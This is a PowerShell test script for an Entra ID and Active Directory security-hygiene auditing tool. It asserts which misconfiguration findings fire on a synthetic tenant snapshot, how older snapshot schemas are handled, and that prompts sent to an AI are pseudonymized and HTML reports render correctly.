Assert-True (@($efG | Where-Object { $_.Type -eq 'entra_ca_excluded_group_weak' -and $_.Detail -match 'dynamic rule .*otherMails' -and $_.Detail -notmatch 'owners' }).Count -eq 1) 'entra: dynamic exclusion group on a user-influenced attribute flagged even with an admin owner'
Assert-True (@($efG | Where-Object { $_.Type -eq 'entra_privileged_group_owner' -and $_.Detail -match 'guest ext\.partner' -and $_.Detail -match 'service principal Backup Automation' }).Count -eq 1) 'entra: guest and service principal owners of a role-holding group flagged'
$entraG5 = Import-ADSnapshot (Join-Path $tmp 'entra.json'); $entraG5.meta.schemaVersion = 5; $entraG5.PSObject.Properties.Remove('groups')
$efG5 = @(Invoke-EntraChecks -Snapshot $entraG5 -Config $ecfg); $neG5 = @(Get-EntraNotEvaluated -Snapshot $entraG5 | ForEach-Object { $_.Type })
Assert-True (@($efG5 | Where-Object { $_.Type -in 'entra_ca_excluded_group_weak', 'entra_privileged_group_owner' }).Count -eq 0 -and ($neG5 -contains 'entra_ca_excluded_group_weak') -and ($neG5 -contains 'entra_privileged_group_owner') -and ($neG5 -notcontains 'entra_connect_app_extra_credentials')) 'entra: schema 5 snapshot: group checks not evaluated and silent, the others still run'
# Conditional Access / security defaults not collected (e.g. a personal account): no "no policy does X" finding may appear.
$entraNoCa = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraNoCa.conditionalAccess = $null; $entraNoCa.securityDefaults = $null
$entraNoCa.meta.collectionErrors = @(@($entraNoCa.meta.collectionErrors) + @(
        [PSCustomObject]@{ section = 'conditionalAccess'; message = 'BadRequest (synthetic)' }, [PSCustomObject]@{ section = 'securityDefaults'; message = 'BadRequest (synthetic)' }))
$efNoCa = @(Invoke-EntraChecks -Snapshot $entraNoCa -Config $ecfg)
$caTypes = @($efNoCa | Where-Object { $script:EntraCheckCatalog[$_.Type].Needs -contains 'conditionalAccess' } | ForEach-Object { $_.Type } | Select-Object -Unique)
Assert-True ($caTypes.Count -eq 0) "entra: no Conditional Access finding when conditionalAccess failed (got $($caTypes -join ','))"
# A tenant where nothing could be collected must not get a score.
$entraGap = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraGap.meta.collectionErrors = @($script:EntraCheckCatalog.Values | ForEach-Object { $_.Needs } | Where-Object { $_ } | Select-Object -Unique | ForEach-Object { [PSCustomObject]@{ section = "$_"; message = 'BadRequest (synthetic)' } })
$gapNE = @(Get-EntraNotEvaluated -Snapshot $entraGap)
$gapScore = Get-HygieneScore -Findings @() -NotEvaluated $gapNE.Count -Total $script:EntraCheckCatalog.Count
Assert-True (-not $gapScore.Reliable) "score: a tenant where nothing was collected is not reliable (coverage $($gapScore.Coverage)%)"
Assert-True (EHas 'entra_admins_without_mfa' 'bob.admin@moosebank.onmicrosoft.com' 'Critical') 'entra: GA without MFA'
Assert-True (EHas 'entra_admins_without_mfa' 'carol.sec@moosebank.onmicrosoft.com') 'entra: Security Admin without MFA'
Assert-True (EHas 'entra_privileged_guest') 'entra: guest in privileged role'
Assert-True (EHas 'entra_app_high_privilege' 'Backup Automation' 'Critical') 'entra: SP with RoleManagement.ReadWrite.Directory'
Assert-True (-not (EHas 'entra_app_high_privilege' 'Monitoring SP')) 'entra: read-only app permission not flagged as takeover'
Assert-True (-not (EHas 'entra_app_high_privilege' 'Benign SP')) 'entra: benign SP not flagged'
Assert-True (EHas 'entra_users_can_register_apps') 'entra: users can register apps'
Assert-True (EHas 'entra_report_only_ca_stale' 'Report-only MFA test') 'entra: report-only CA policy flagged'
Assert-True (EHas 'entra_app_credential_expiring' 'Legacy Sync App') 'entra: expiring app secret'
Assert-True (EHas 'entra_app_credential_expiring' 'Reporting App') 'entra: expired app secret'
Assert-True (EHas 'entra_stale_guest') 'entra: stale guest'
Assert-True (-not (EHas 'entra_global_admins_excessive') -and -not (EHas 'entra_global_admins_too_few')) 'entra: 3 GAs = neither excessive nor too few'
# PIM-eligible admins are checked like active ones, and count towards the Global Administrator total.
$entraElig = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$gaRole = $entraElig.directoryRoles | Where-Object { "$($_.roleTemplateId)" -eq '62e90394-69f5-4237-9190-012177145e10' }
$eligUser = @($entraElig.users | Where-Object { $_.userType -eq 'Member' -and $_.enabled -and $_.mfaRegistered -eq $false -and @($gaRole.members) -notcontains $_.id })[0]
if ($eligUser) {
    $gaRole.members = @(@($gaRole.members)[0])
    $entraElig.pim.eligible = @($entraElig.pim.eligible) + [PSCustomObject]@{ principalId = $eligUser.id; roleDefinitionId = '62e90394-69f5-4237-9190-012177145e10'; assignmentType = 'Eligible' }
    $eligF = @(Invoke-EntraChecks -Snapshot $entraElig -Config $ecfg)
    Assert-True (@($eligF | Where-Object { $_.Type -eq 'entra_admins_without_mfa' -and $_.Object -eq $eligUser.upn }).Count -eq 1) 'entra: an eligible-only admin without MFA is flagged'
    Assert-True (@($eligF | Where-Object { $_.Type -eq 'entra_global_admins_too_few' }).Count -eq 0) 'entra: 1 active + 1 eligible Global Administrator is not "too few"'
}
# GPO precedence: enforced domain link beats enforced OU link; the last gPLink entry is link order 1.
$gpoT = [pscustomobject]@{
    gpos = @(@{ guid = '{A}'; displayName = 'OU-enforced' }, @{ guid = '{B}'; displayName = 'Dom-enforced' }, @{ guid = '{C}'; displayName = 'OU-weak' }, @{ guid = '{D}'; displayName = 'OU-strong' })
    dcOuLinks = @(@{ guid = '{C}'; enabled = $true; enforced = $false }, @{ guid = '{D}'; enabled = $true; enforced = $false }, @{ guid = '{A}'; enabled = $true; enforced = $true })
    domainRootLinks = @(@{ guid = '{B}'; enabled = $true; enforced = $true })
}
Assert-True ((@(Get-EffectiveGpoOrder $gpoT | ForEach-Object { $_.displayName }) -join '>') -eq 'Dom-enforced>OU-enforced>OU-strong>OU-weak') 'gpo: enforced domain > enforced OU > last gPLink entry first'
# A role read without members is 0 members, and a CA list read as [null] targets nothing.
$entraNull = Import-ADSnapshot (Join-Path $tmp 'entra.json')
($entraNull.directoryRoles | Where-Object { "$($_.roleTemplateId)" -eq '62e90394-69f5-4237-9190-012177145e10' }).members = $null
$gaNull = @(Invoke-EntraChecks -Snapshot $entraNull -Config $ecfg | Where-Object { $_.Type -eq 'entra_global_admins_too_few' })
Assert-True ($gaNull.Count -eq 1 -and $gaNull[0].Detail -match '^0 Global') "entra: GA role with members null counts 0, not 1 (got: $($gaNull.Detail))"
$caNull = [PSCustomObject]@{ conditionalAccess = @([PSCustomObject]@{ state = 'enabled'; grantControls = @('mfa'); authStrengthId = ''; includeRoles = @($null); includeUsers = @($null) }) }
Assert-True (-not (Test-CaRequiresMfaForAdmins $caNull)) 'entra: an MFA policy whose role list reads as [null] does not cover the admins'
# Schema 2 checks (CIS M365 / Microsoft Entra best practices)
Assert-True (EHas 'entra_admin_synced_from_onprem' 'dave.appadmin@moosebank.onmicrosoft.com' 'High') 'entra: admin synced from on-premises'
Assert-True (-not (EHas 'entra_admin_synced_from_onprem' 'user10@moosebank.onmicrosoft.com')) 'entra: synced non-admin not flagged'
Assert-True (EHas 'entra_pim_not_used' 'admin roles' 'Medium') 'entra: 4 permanent admins > 2 emergency accounts'
Assert-True (EHas 'entra_no_phishing_resistant_admins') 'entra: no phishing-resistant MFA for admins'
Assert-True (-not (EHas 'entra_device_code_flow_allowed')) 'entra: device code blocked -> not flagged'
Assert-True ((@($ef | Where-Object { $_.Type -eq 'entra_risk_policies_missing' })[0].Detail) -match 'user risk' -and (@($ef | Where-Object { $_.Type -eq 'entra_risk_policies_missing' })[0].Detail) -notmatch 'sign-in risk') 'entra: only user-risk policy missing'
Assert-True (EHas 'entra_admin_sign_in_frequency') 'entra: no admin sign-in frequency'
Assert-True ((@($ef | Where-Object { $_.Type -eq 'entra_weak_auth_methods' })[0].Detail) -match 'Sms' -and (@($ef | Where-Object { $_.Type -eq 'entra_weak_auth_methods' })[0].Detail) -notmatch 'Voice') 'entra: enabled weak methods listed, disabled ones not'
Assert-True (EHas 'entra_users_can_create_tenants') 'entra: users can create tenants'
Assert-True (EHas 'entra_users_can_create_security_groups') 'entra: users can create security groups (CIS 5.1.3.1)'
Assert-True (EHas 'entra_no_periodic_reauth') 'entra: no periodic reauthentication for all users (CIS 5.2.2.13)'
Assert-True (EHas 'entra_sign_in_risk_not_blocked') 'entra: sign-in risk only gets MFA, not blocked (CIS 5.2.2.8)'
# A policy that does block medium + high sign-in risk satisfies 5.2.2.8.
$entraRisk = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraRisk.conditionalAccess = @($entraRisk.conditionalAccess) + [PSCustomObject]@{ id = 'r'; displayName = 'Block risky sign-ins'; state = 'enabled'; includeUsers = @('All'); excludeUsers = @(); includeRoles = @()
    includeApplications = @('All'); clientAppTypes = @('all'); userRiskLevels = @(); signInRiskLevels = @('high', 'medium'); transferMethods = ''; grantControls = @('block'); authStrengthId = ''; signInFrequency = $false }
Assert-True (-not @(Invoke-EntraChecks -Snapshot $entraRisk -Config $ecfg | Where-Object { $_.Type -eq 'entra_sign_in_risk_not_blocked' }).Count) 'entra: blocking policy for medium + high sign-in risk satisfies the check'
# Schema 3: the rest of CIS M365 v7 that Graph can read.
Assert-True (EHas 'entra_admin_inactive' 'ext.partner_gmail.com#EXT#@moosebank.onmicrosoft.com') 'entra: admin with no sign-in for 400 days'
Assert-True (-not (EHas 'entra_admin_inactive' 'alice.ceo@moosebank.onmicrosoft.com')) 'entra: active admin not flagged as inactive'
Assert-True (EHas 'entra_no_emergency_access') 'entra: no account excluded from every CA policy (CIS 1.1.2)'
Assert-True ((EHas 'entra_admin_licensed' 'alice.ceo@moosebank.onmicrosoft.com') -and -not (EHas 'entra_admin_licensed' 'bob.admin@moosebank.onmicrosoft.com')) 'entra: admin with E5 flagged, admin with only Entra ID P2 not (CIS 1.1.4)'
Assert-True ((EHas 'entra_per_user_mfa_admins' 'bob.admin@moosebank.onmicrosoft.com') -and -not (EHas 'entra_per_user_mfa_admins' 'alice.ceo@moosebank.onmicrosoft.com')) 'entra: per-user MFA enforced flagged, disabled not (CIS 5.1.2.1)'
Assert-True ((@($ef | Where-Object { $_.Type -eq 'entra_users_not_mfa_capable' })[0].Object) -eq '4 users') 'entra: members not MFA capable counted (CIS 5.2.3.4)'
Assert-True ((EHas 'entra_password_expiry_set' 'moosebank-cloud.example') -and -not (EHas 'entra_password_expiry_set' 'moosebank.onmicrosoft.com')) 'entra: expiring domain flagged, never-expire domain not (CIS 1.3.1)'
Assert-True (EHas 'entra_idle_timeout_missing') 'entra: no idle session timeout (CIS 1.3.2)'
Assert-True (EHas 'entra_kmsi_shown') 'entra: stay signed in shown (CIS 5.1.2.5)'
Assert-True (EHas 'entra_users_can_create_m365_groups') 'entra: users can create M365 groups (CIS 5.1.3.4)'
Assert-True ((EHas 'entra_device_join_unrestricted') -and (EHas 'entra_device_quota_high') -and (EHas 'entra_device_join_ga_local_admin') -and (EHas 'entra_device_join_user_local_admin' '' 'Medium') -and (EHas 'entra_device_laps_off')) 'entra: device settings (CIS 5.1.4.1-5)'
Assert-True (EHas 'entra_users_read_bitlocker_keys') 'entra: users can read BitLocker keys (CIS 5.1.4.6)'
Assert-True ((@($ef | Where-Object { $_.Type -eq 'entra_app_management_policy_weak' })[0].Detail) -match 'policy is off') 'entra: app management policy off (CIS 5.1.5.3-6)'
Assert-True (EHas 'entra_password_hash_sync_off') 'entra: synced tenant without password hash sync (CIS 5.1.8.1)'
Assert-True ((@($ef | Where-Object { $_.Type -eq 'entra_admin_sign_in_frequency' })[0].Detail) -match 'non-persistent browser') 'entra: admin sessions lack frequency and non-persistent browser (CIS 5.2.2.4)'
Assert-True ((EHas 'entra_no_managed_device') -and (EHas 'entra_security_info_registration') -and (EHas 'entra_intune_enrollment_reauth')) 'entra: managed device, registration, Intune enrollment (CIS 5.2.2.9-11)'
Assert-True ((EHas 'entra_no_geo_restriction') -and -not (EHas 'entra_no_trusted_locations')) 'entra: country list unused flagged, trusted HQ range satisfies 5.2.2.14'
Assert-True ((EHas 'entra_token_protection_off') -and (EHas 'entra_auth_transfer_allowed')) 'entra: token protection and authentication transfer (CIS 5.2.2.16-17)'
Assert-True (((@($ef | Where-Object { $_.Type -eq 'entra_authenticator_context_off' })[0].Detail) -match 'location: default') -and (EHas 'entra_system_preferred_mfa_off') -and (EHas 'entra_authenticator_lite_on')) 'entra: Authenticator context, system-preferred MFA, Authenticator Lite (CIS 5.2.3.1, .6, .10)'
Assert-True ((EHas 'entra_no_admin_access_review') -and -not (EHas 'entra_no_guest_access_review')) 'entra: admin roles not reviewed, guests reviewed (CIS 5.3.2-3)'
Assert-True (((@($ef | Where-Object { $_.Type -eq 'entra_pim_activation_no_approval' })[0].Detail) -match 'Privileged Role Administrator') -and ((@($ef | Where-Object { $_.Type -eq 'entra_pim_activation_no_approval' })[0].Detail) -notmatch 'Global Administrator')) 'entra: only the role without approval is listed (CIS 5.3.4-5)'
# Schema 4: non-human identities, consent, hybrid.
Assert-True ((EHas 'entra_risky_delegated_grant' 'Mail Helper Pro' 'Medium') -and -not (EHas 'entra_risky_delegated_grant' 'Monitoring SP')) 'entra: third-party mail grant flagged, own harmless admin grant not'
Assert-True ((@($ef | Where-Object { $_.Type -eq 'entra_privileged_app_owner' })[0].Detail) -match 'user12') 'entra: regular user owning a tenant-takeover app'
Assert-True ((EHas 'entra_first_party_sp_credentials' 'Office 365 Exchange Online' 'High') -and -not (EHas 'entra_first_party_sp_credentials' 'Mail Helper Pro')) 'entra: credential on a Microsoft app flagged, third-party app without credential not'
Assert-True (EHas 'entra_sp_in_admin_role' 'Backup Automation' 'High') 'entra: service principal in an admin role'
Assert-True ((EHas 'entra_admin_password_old' 'alice.ceo@moosebank.onmicrosoft.com') -and -not (EHas 'entra_admin_password_old' 'bob.admin@moosebank.onmicrosoft.com')) 'entra: 500-day admin password flagged, 30-day not'
Assert-True ((EHas 'entra_admin_no_phishing_resistant_method' 'bob.admin@moosebank.onmicrosoft.com') -and -not (EHas 'entra_admin_no_phishing_resistant_method' 'alice.ceo@moosebank.onmicrosoft.com')) 'entra: admin with SMS only flagged, admin with FIDO2 not'
Assert-True (EHas 'entra_sync_stale') 'entra: directory sync 3 days old'
Assert-True (EHas 'entra_cross_tenant_mfa_trust') 'entra: MFA trusted from any tenant'
Assert-True ((EHas 'entra_app_insecure_redirect' 'Legacy Sync App') -and -not (EHas 'entra_app_insecure_redirect' 'Healthy App')) 'entra: HTTP redirect flagged, HTTPS and localhost not'
Assert-True (EHas 'entra_federated_domain' 'moosebank.example' 'Medium') 'entra: federated domain trusting IdP MFA = Medium'
# Schema 5: cross-tenant direct connect, entitlement management, workload identity CA.
Assert-True ((@($ef | Where-Object { $_.Type -eq 'entra_b2b_direct_connect_open' })[0].Detail) -match 'inbound' -and (@($ef | Where-Object { $_.Type -eq 'entra_b2b_direct_connect_open' })[0].Detail) -notmatch 'outbound') 'entra: B2B direct connect open inbound only'
Assert-True ((EHas 'entra_access_package_external_no_approval' 'Project Elk partners' 'High') -and -not (EHas 'entra_access_package_external_no_approval' 'Vendor portal')) 'entra: external package without approval flagged, vetted vendors with approval not'
Assert-True ((EHas 'entra_access_package_no_expiry' 'Finance share') -and -not (EHas 'entra_access_package_no_expiry' 'Project Elk partners')) 'entra: package without expiry or review flagged'
Assert-True (((@($ef | Where-Object { $_.Type -eq 'entra_no_workload_identity_ca' })[0].Detail) -match 'Backup Automation') -and ((@($ef | Where-Object { $_.Type -eq 'entra_no_workload_identity_ca' })[0].Detail) -notmatch 'Office 365|func-payroll-mi')) 'entra: own privileged app without workload CA; Microsoft app and managed identity not counted'
Assert-True (EHas 'entra_app_high_privilege' 'func-payroll-mi' 'Critical') 'entra: managed identity with a tenant-wide permission still flagged as high privilege'
$entraWl = Import-ADSnapshot (Join-Path $tmp 'entra.json')
@($entraWl.conditionalAccess)[1].includeServicePrincipals = @('ServicePrincipalsInMyTenant')
Assert-True (-not @(Invoke-EntraChecks -Snapshot $entraWl -Config $ecfg | Where-Object { $_.Type -eq 'entra_no_workload_identity_ca' }).Count) 'entra: a policy on service principals satisfies workload CA'
$entraV4 = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraV4.meta.schemaVersion = 4
$entraV4.PSObject.Properties.Remove('accessPackages')
$v5Types = @('entra_b2b_direct_connect_open', 'entra_access_package_external_no_approval', 'entra_access_package_no_expiry', 'entra_no_workload_identity_ca')
Assert-True (-not @(Invoke-EntraChecks -Snapshot $entraV4 -Config $ecfg | Where-Object { $v5Types -contains $_.Type }).Count) 'entra v4: no findings from schema 5 data'
$neV4 = @(Get-EntraNotEvaluated -Snapshot $entraV4 | ForEach-Object { $_.Type })
Assert-True (@($v5Types | Where-Object { $neV4 -notcontains $_ }).Count -eq 0) 'entra v4: schema 5 checks listed as not evaluated'
$epz5 = New-EntraPseudonymizer -Snapshot $entra
$eprompt5 = New-EntraAiPrompt -Findings $ef -Pz $epz5 -Snapshot $entra -Score (Get-HygieneScore -Findings $ef)
Assert-True ($eprompt5.IndexOf('Project Elk', [StringComparison]::OrdinalIgnoreCase) -lt 0 -and $eprompt5.IndexOf('Finance share', [StringComparison]::OrdinalIgnoreCase) -lt 0) 'entra prompt: access package names pseudonymized'
# A schema 3 snapshot: none of the schema 4 checks fire, and they show as not evaluated.
$entraV3 = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraV3.meta.schemaVersion = 3
foreach ($p in 'oauthGrants', 'crossTenant') { $entraV3.PSObject.Properties.Remove($p) }
$v4Types = @('entra_privileged_app_owner', 'entra_sp_in_admin_role', 'entra_admin_password_old', 'entra_admin_no_phishing_resistant_method', 'entra_sync_stale', 'entra_app_insecure_redirect', 'entra_federated_domain', 'entra_risky_delegated_grant', 'entra_cross_tenant_mfa_trust')
Assert-True (-not @(Invoke-EntraChecks -Snapshot $entraV3 -Config $ecfg | Where-Object { $v4Types -contains $_.Type }).Count) 'entra v3: no findings from schema 4 data'
$neV3 = @(Get-EntraNotEvaluated -Snapshot $entraV3 | ForEach-Object { $_.Type })
Assert-True (@($v4Types | Where-Object { $neV3 -notcontains $_ }).Count -eq 0) 'entra v3: schema 4 checks listed as not evaluated'
# Fixing the gaps makes the findings go away.
$entraFix = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraFix.deviceRegistration.joinAllowedFor = 'selected'; $entraFix.deviceRegistration.userDeviceQuota = 10; $entraFix.deviceRegistration.globalAdminsAreLocalAdmins = $false
$entraFix.deviceRegistration.registeringUsersLocalAdmin = 'none'; $entraFix.deviceRegistration.lapsEnabled = $true
$entraFix.authenticatorSettings.showLocation = 'enabled'; $entraFix.authenticatorSettings.systemPreferred = 'enabled'; $entraFix.authenticatorSettings.companionApp = 'disabled'
$entraFix.appManagementPolicy = [PSCustomObject]@{ isEnabled = $true; keyRestrictions = @([PSCustomObject]@{ type = 'asymmetricKeyLifetime'; state = 'enabled'; maxLifetime = 'P90D' })
    passwordRestrictions = @([PSCustomObject]@{ type = 'passwordAddition'; state = 'enabled'; maxLifetime = '' }, [PSCustomObject]@{ type = 'passwordLifetime'; state = 'enabled'; maxLifetime = 'P180D' }, [PSCustomObject]@{ type = 'customPasswordAddition'; state = 'enabled'; maxLifetime = '' }) }
foreach ($p in @($entraFix.conditionalAccess)) { $p.excludeUsers = @('breakglass-1') }
$fixedTypes = @(Invoke-EntraChecks -Snapshot $entraFix -Config $ecfg | ForEach-Object { $_.Type })
Assert-True (-not @($fixedTypes | Where-Object { $_ -in 'entra_device_join_unrestricted', 'entra_device_quota_high', 'entra_device_join_ga_local_admin', 'entra_device_join_user_local_admin', 'entra_device_laps_off',
            'entra_authenticator_context_off', 'entra_system_preferred_mfa_off', 'entra_authenticator_lite_on', 'entra_app_management_policy_weak', 'entra_no_emergency_access' }).Count) 'entra: compliant settings produce no schema 3 findings'
# A schema 2 snapshot: no schema 3 findings, and they show as not evaluated.
$entraV2 = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraV2.meta.schemaVersion = 2
foreach ($p in 'pimPolicies', 'authenticatorSettings', 'groupCreation', 'deviceRegistration', 'appManagementPolicy', 'domains', 'idleTimeout', 'branding', 'onPremSync', 'accessReviews', 'namedLocations', 'licenses', 'perUserMfa') { $entraV2.PSObject.Properties.Remove($p) }
$v3Types = @('entra_no_emergency_access', 'entra_admin_licensed', 'entra_users_not_mfa_capable', 'entra_no_managed_device', 'entra_token_protection_off', 'entra_device_laps_off', 'entra_pim_activation_no_approval', 'entra_users_read_bitlocker_keys')
Assert-True (-not @(Invoke-EntraChecks -Snapshot $entraV2 -Config $ecfg | Where-Object { $v3Types -contains $_.Type }).Count) 'entra v2: no findings from schema 3 data it does not have'
$neV2 = @(Get-EntraNotEvaluated -Snapshot $entraV2 | ForEach-Object { $_.Type })
Assert-True (@($v3Types | Where-Object { $neV2 -notcontains $_ }).Count -eq 0) 'entra v2: schema 3 checks listed as not evaluated'
# No sign-in data (no P1): checks based on last sign-in stay silent.
$entraNoSignIn = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraNoSignIn.meta.collectionErrors = @([PSCustomObject]@{ section = 'signInActivity'; message = 'no P1 (synthetic)' })
$efNoSignIn = @(Invoke-EntraChecks -Snapshot $entraNoSignIn -Config $ecfg | ForEach-Object { $_.Type })
Assert-True (-not ($efNoSignIn -contains 'entra_stale_guest') -and -not ($efNoSignIn -contains 'entra_admin_inactive')) 'entra: without sign-in data, stale guest and inactive admin stay silent'
# CIS 5.1.6.3: members inviting guests is flagged too; admins-only is fine.
$entraInv = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraInv.authorizationPolicy.allowInvitesFrom = 'adminsGuestInvitersAndAllMembers'
$okMembers = @(Invoke-EntraChecks -Snapshot $entraInv -Config $ecfg | Where-Object { $_.Type -eq 'entra_guest_invite_open' }).Count -eq 1
$entraInv.authorizationPolicy.allowInvitesFrom = 'adminsAndGuestInviters'
$okAdmins = @(Invoke-EntraChecks -Snapshot $entraInv -Config $ecfg | Where-Object { $_.Type -eq 'entra_guest_invite_open' }).Count -eq 0
Assert-True ($okMembers -and $okAdmins) 'entra: guest invitations by all members flagged, admins-only not'
Assert-True (EHas 'entra_user_consent_allowed' '' 'Medium') 'entra: legacy user consent = Medium'
Assert-True (EHas 'entra_guest_access_not_restricted' '' 'Low') 'entra: default guest access = Low'
Assert-True (EHas 'entra_banned_passwords_off') 'entra: custom banned passwords off'
Assert-True (EHas 'entra_smart_lockout_weak') 'entra: smart lockout 20 / 30 s flagged'
Assert-True ((EHas 'entra_app_secret_long_lived' 'Legacy Sync App') -and -not (EHas 'entra_app_secret_long_lived' 'Healthy App')) 'entra: 730-day secret flagged, 170-day not'
# An MFA requirement through an authentication strength counts as MFA.
$entraStr = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraStr.conditionalAccess = @($entraStr.conditionalAccess) + [PSCustomObject]@{ id = 'x'; displayName = 'Admins phishing-resistant'; state = 'enabled'; includeUsers = @(); excludeUsers = @(); includeRoles = @('62e90394-69f5-4237-9190-012177145e10')
    includeApplications = @('All'); clientAppTypes = @('all'); userRiskLevels = @(); signInRiskLevels = @(); transferMethods = ''; grantControls = @(); authStrengthId = '00000000-0000-0000-0000-000000000004'; signInFrequency = $true
    excludeGroups = @(); includeUserActions = @(); includeLocations = @(); excludeLocations = @(); signInFrequencyInterval = 'timeBased'; persistentBrowser = 'never'; tokenProtection = $false }
$efStr = @(Invoke-EntraChecks -Snapshot $entraStr -Config $ecfg)
Assert-True (-not @($efStr | Where-Object { $_.Type -in 'entra_no_ca_mfa_admins', 'entra_no_phishing_resistant_admins', 'entra_admin_sign_in_frequency' }).Count) 'entra: authentication-strength policy satisfies admin MFA, phishing resistance and sign-in frequency'
# A schema 1 snapshot (older collector) must not produce false positives on the new checks.
$entraV1 = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraV1.meta.schemaVersion = 1
foreach ($p in 'authenticationMethods', 'passwordSettings', 'pim') { $entraV1.PSObject.Properties.Remove($p) }
$efV1 = @(Invoke-EntraChecks -Snapshot $entraV1 -Config $ecfg)
$neV1 = @(Get-EntraNotEvaluated -Snapshot $entraV1 | ForEach-Object { $_.Type })
Assert-True (-not @($efV1 | Where-Object { $_.Type -in 'entra_no_phishing_resistant_admins', 'entra_weak_auth_methods', 'entra_pim_not_used', 'entra_banned_passwords_off', 'entra_no_periodic_reauth', 'entra_sign_in_risk_not_blocked' }).Count) 'entra v1: no findings from data it does not have'
Assert-True (($neV1 -contains 'entra_no_phishing_resistant_admins') -and ($neV1 -contains 'entra_pim_not_used') -and ($neV1 -contains 'entra_weak_auth_methods')) 'entra v1: new checks listed as not evaluated'
# Entra AI pseudonymization + report
$epz = New-EntraPseudonymizer -Snapshot $entra
$eprompt = New-EntraAiPrompt -Findings $ef -Pz $epz -Snapshot $entra -Score (Get-HygieneScore -Findings $ef)
Assert-True (@(Test-EntraLeak -Pz $epz -Text $eprompt).Count -eq 0) "entra leak check clean: $((Test-EntraLeak -Pz $epz -Text $eprompt) -join ', ')"
Assert-True ($eprompt -match '(?m)^Recent attack vectors' -and $eprompt -match '(?m)^- entra_intune_no_multi_admin_approval: Mass device wipe' -and $eprompt -match '(?m)^- entra_users_can_consent: OAuth consent phishing') 'entra prompt lists the fired checks tied to recent attacks'
foreach ($secret in 'moosebank', 'onmicrosoft', 'bob.admin', 'Backup Automation', '11111111-2222', 'gmail') {
    Assert-True ($eprompt.IndexOf($secret, [StringComparison]::OrdinalIgnoreCase) -lt 0) "entra prompt must not contain '$secret'"
}
$escore = Get-HygieneScore -Findings $ef
$ehtml = ConvertTo-EntraReportHtml -Snapshot $entra -Findings $ef -Score $escore -NotEvaluated @() -ToolVersion 'test' -ElapsedText '0s' -AiResult $null
Assert-True ($ehtml -match '</html>\s*$' -and $ehtml -match 'Entra ID Hygiene Report' -and ([regex]::Matches($ehtml, "class='pie-chart-wrap'")).Count -ge 2) 'entra HTML renders the finding donuts'
Assert-True ($ehtml -match 'Attack-path map \(toward the admin roles\)' -and $ehtml -match "font-weight='700'>Any user</text>") 'entra HTML has the attack map with the any-user entry box'
Assert-True (($ehtml -match 'Users by type') -and ($ehtml -match 'MFA registration') -and ($ehtml -match 'Service principals') -and ($ehtml -match 'Tenant at a glance') -and ($ehtml -match 'Privileged role assignments')) 'entra HTML has the tenant info donuts and the at-a-glance table'
Assert-True ($ehtml -match 'id="tab-dashboard"' -and $ehtml -match 'id="tab-details"' -and $ehtml -match 'function idwTab' -and ([regex]::Matches($ehtml, 'class="fw-name"')).Count -eq 4 -and $ehtml -match 'Top risks') 'entra HTML has the same dashboard and tabs'
# A tenant with no Entra ID P1/P2 and no CA policy: one note instead of the "no policy" findings; security defaults still checked.
$entraFree = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entraFree.licenses = @(); $entraFree.conditionalAccess = @(); $entraFree.securityDefaults = $true
foreach ($u in @($entraFree.users)) { $u.licenses = @() }
$efFree = @(Invoke-EntraChecks -Snapshot $entraFree -Config $ecfg)
$freeCa = @($efFree | Where-Object { $_.Type -ne 'entra_ca_not_available' -and $script:EntraCheckCatalog[$_.Type].Needs -contains 'conditionalAccess' })
Assert-True (@($efFree | Where-Object { $_.Type -eq 'entra_ca_not_available' }).Count -eq 1) 'entra: no P1/P2 and no CA policy gives the single "CA not available" note'
Assert-True ($freeCa.Count -eq 0) "entra: no CA-based finding without a P1/P2 licence (got $(@($freeCa | ForEach-Object { $_.Type } | Select-Object -Unique) -join ','))"
$entraFree.securityDefaults = $false
Assert-True (@(Invoke-EntraChecks -Snapshot $entraFree -Config $ecfg | Where-Object { $_.Type -eq 'entra_security_defaults_off' }).Count -eq 1) 'entra: without P1/P2, security defaults off is still flagged'
Assert-True (@($ef | Where-Object { $_.Type -eq 'entra_ca_not_available' }).Count -eq 0) 'entra: a P2 tenant does not get the "CA not available" note'
# Not-evaluated when a section fails
$entra2 = Import-ADSnapshot (Join-Path $tmp 'entra.json')
$entra2.meta.collectionErrors = @([PSCustomObject]@{ section = 'mfaRegistration'; message = 'no audit log scope (synthetic)' })
$ene = @(Get-EntraNotEvaluated -Snapshot $entra2)
Assert-True (@($ene | Where-Object { $_.Type -eq 'entra_admins_without_mfa' }).Count -eq 1) 'entra: mfa check not-evaluated when reports section fails'

# ------------------------------------------------------------ AI prompt files
# An empty key stops right before the HTTP call, so nothing goes out.
# ----------------------------------------------- collection gaps are never an all-clear
# A section that could not be read must not invent findings, and a check that goes quiet
# because of it has to turn up in the "not evaluated" list.
Write-Host "[collection gaps]"
function New-GapSnapshot {
    param([string[]]$Sections)
    $g = Import-ADSnapshot (Join-Path $tmp 'demo.json')
    foreach ($s in $Sections) { $g.PSObject.Properties.Remove($s) }
    $g.meta.collectionErrors = @($Sections | ForEach-Object { [PSCustomObject]@{ section = $_; message = 'synthetic: could not be read' } })
    return $g
}
function GapCount { param($R, [string]$Type) @($R.Findings | Where-Object { $_.Type -eq $Type }).Count }
function GapListed { param($R, [string]$Type) (@($R.NotEvaluated | ForEach-Object { $_.Type }) -contains $Type) }
# Only the DC list: the computer objects still say which host is a DC, so both checks run on.
$gapDc = Invoke-Analysis (New-GapSnapshot 'domainControllers')
Assert-True ((GapCount $gapDc 'fsmo_holder_invalid') -eq 1 -and (GapCount $gapDc 'dhcp_on_dc') -eq 1) 'DC list unreadable: the computer objects still identify the DCs (no invented FSMO findings)'
# Neither source: nothing can be told from a DC name, so both are listed instead of clean.
$gapDcAll = Invoke-Analysis (New-GapSnapshot @('domainControllers', 'computers'))
Assert-True ((GapCount $gapDcAll 'fsmo_holder_invalid') -eq 0 -and (GapListed $gapDcAll 'fsmo_holder_invalid')) 'no DC can be identified: FSMO holders not evaluated instead of all invalid'
